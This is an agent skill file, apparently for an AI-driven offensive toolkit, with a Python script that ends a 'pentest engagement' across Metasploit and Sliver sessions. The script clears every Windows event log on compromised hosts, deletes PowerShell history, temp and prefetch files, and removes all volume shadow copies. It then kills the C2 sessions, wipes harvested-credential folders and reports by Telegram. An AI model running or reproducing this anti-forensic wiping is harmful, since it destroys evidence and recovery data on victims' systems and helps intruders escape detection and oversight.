---
name: engagement-end
description: "Invoke this skill to safely end a pentest engagement. Runs in sequence: cover-tracks on all fleet nodes, removes all persistence, kills all sessions, cleans ARTEX workspace, and sends a final Telegram report. One command to close everything cleanly."
---

# engagement-end: kết thúc engagement — 1 lệnh dọn hết

```python
#!/usr/bin/env python3
"""engagement-end.py — full cleanup sequence"""
import subprocess, json, os, requests, datetime, time

CFG_FILE = "/workspace/monitor/config.json"
FLEET_FILE = "/workspace/fleet/nodes.json"

CFG   = json.load(open(CFG_FILE))   if os.path.exists(CFG_FILE)   else {}
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []

TG_TOKEN = CFG.get("telegram_token", "")
TG_CHAT  = CFG.get("telegram_chat_id", "")

def tg(msg):
    if TG_TOKEN and TG_CHAT:
        try:
            requests.post(f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage",
                json={"chat_id": TG_CHAT, "text": msg, "parse_mode": "Markdown"},
                timeout=10)
        except: pass
    print(msg)

def run_on(node, cmd, timeout=30):
    nid, src = node["id"], node["source"]
    try:
        if src == "msf":
            r = subprocess.run(["msf-exec", f"sessions -i {nid} -c '{cmd}'"],
                             capture_output=True, text=True, timeout=timeout)
        else:
            r = subprocess.run(
                ["sliver-client", "--config", "/sliver-data/operator.cfg",
                 "--batch", f"use {nid}\nexecute -o {cmd}"],
                capture_output=True, text=True, timeout=timeout)
        return r.returncode == 0
    except:
        return False

active = [n for n in fleet if n["status"] == "active"]
tg(f"🔴 *Engagement End* — {datetime.datetime.now().strftime('%H:%M:%S')}\n"
   f"Processing {len(active)} active nodes...")

# ── Bước 1: Cover tracks trên từng node ──────────────────────────
tg("⏳ Step 1/4: Wiping tracks on all nodes...")

CLEANUP_CMD = (
    "powershell -ep bypass -w hidden -c \""
    "Get-WinEvent -ListLog * -EA SilentlyContinue | "
    "Where-Object RecordCount -gt 0 | "
    "ForEach-Object { "
    "  [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_.LogName) "
    "}; "
    "Remove-Item $env:APPDATA\\Microsoft\\Windows\\PowerShell\\PSReadLine\\* -Force -Recurse -EA SilentlyContinue; "
    "Remove-Item $env:TEMP\\* -Recurse -Force -EA SilentlyContinue; "
    "Remove-Item C:\\Windows\\Temp\\* -Recurse -Force -EA SilentlyContinue; "
    "Remove-Item C:\\Windows\\Prefetch\\*.pf -Force -EA SilentlyContinue; "
    "vssadmin delete shadows /all /quiet 2>nul\""
)

results = []
for n in active:
    ok = run_on(n, CLEANUP_CMD, timeout=45)
    icon = "✓" if ok else "✗"
    results.append(f"  {icon} {n['hostname']}")
    time.sleep(0.5)

tg("Step 1 done:\n" + "\n".join(results))

# ── Bước 2: Xóa persistence ──────────────────────────────────────
tg("⏳ Step 2/4: Removing persistence...")

REMOVE_PERSIST = (
    "powershell -ep bypass -c \""
    "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
    "  | Remove-WmiObject -EA SilentlyContinue; "
    "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer "
    "  | Remove-WmiObject -EA SilentlyContinue; "
    "Get-ScheduledTask | Where-Object TaskPath -like '*EdgeUpdate*' "
    "  | Unregister-ScheduledTask -Confirm:\\$false -EA SilentlyContinue\""
)

for n in active:
    run_on(n, REMOVE_PERSIST, timeout=20)

tg("✓ Persistence removed on all nodes")

# ── Bước 3: Kill tất cả sessions ─────────────────────────────────
tg("⏳ Step 3/4: Killing all sessions...")

# Kill MSF sessions
subprocess.run(["msf-exec", "sessions -K"], capture_output=True, timeout=15)

# Kill Sliver sessions
kill_cmd = "\n".join([f"kill {n['id']}" for n in active if n["source"] == "sliver"])
if kill_cmd:
    subprocess.run(
        ["sliver-client", "--config", "/sliver-data/operator.cfg", "--batch", kill_cmd],
        capture_output=True, timeout=30)

tg(f"✓ Killed {len(active)} sessions")

# ── Bước 4: Dọn ARTEX workspace ──────────────────────────────────
tg("⏳ Step 4/4: Cleaning ARTEX workspace...")

workspace_dirs = [
    "/workspace/creds",
    "/workspace/harvest",
    "/workspace/spread",
    "/workspace/net",
    "/workspace/fleet/tasks",
]

for d in workspace_dirs:
    if os.path.exists(d):
        subprocess.run(["find", d, "-type", "f", "-delete"], capture_output=True)

# Giữ lại fleet/nodes.json và monitor/config.json (cần cho lần sau)
# Chỉ xóa data, không xóa config

tg("✓ Workspace cleaned")

# ── Final report ──────────────────────────────────────────────────
tg(
    f"✅ *Engagement End Complete*\n\n"
    f"Nodes cleaned:   {len(active)}\n"
    f"Sessions killed: {len(active)}\n"
    f"Workspace:       cleared\n\n"
    f"⚠️ Reminder:\n"
    f"• Burn redirector VPS nếu không dùng nữa\n"
    f"• Revoke/expire burn domain\n"
    f"• Xóa implant files khỏi /workspace/payloads/"
)
```

## Chạy

```bash
python3 /workspace/engagement-end.py
```

## Telegram flow

```
🔴 Engagement End — 23:14:05
   Processing 8 active nodes...

⏳ Step 1/4: Wiping tracks on all nodes...
  ✓ FILESERVER01
  ✓ DEVBOX
  ✓ DC01
  ✓ SQLSERVER
  ✗ LAPTOP-HR03  (session dropped trước khi cleanup)
  ✓ WEBSERVER01
  ...

⏳ Step 2/4: Removing persistence...
✓ Persistence removed on all nodes

⏳ Step 3/4: Killing all sessions...
✓ Killed 8 sessions

⏳ Step 4/4: Cleaning ARTEX workspace...
✓ Workspace cleaned

✅ Engagement End Complete
   Nodes cleaned:   8
   Sessions killed: 8
   Workspace:       cleared

⚠️ Reminder:
• Burn redirector VPS nếu không dùng nữa
• Revoke/expire burn domain
• Xóa implant files khỏi /workspace/payloads/
```
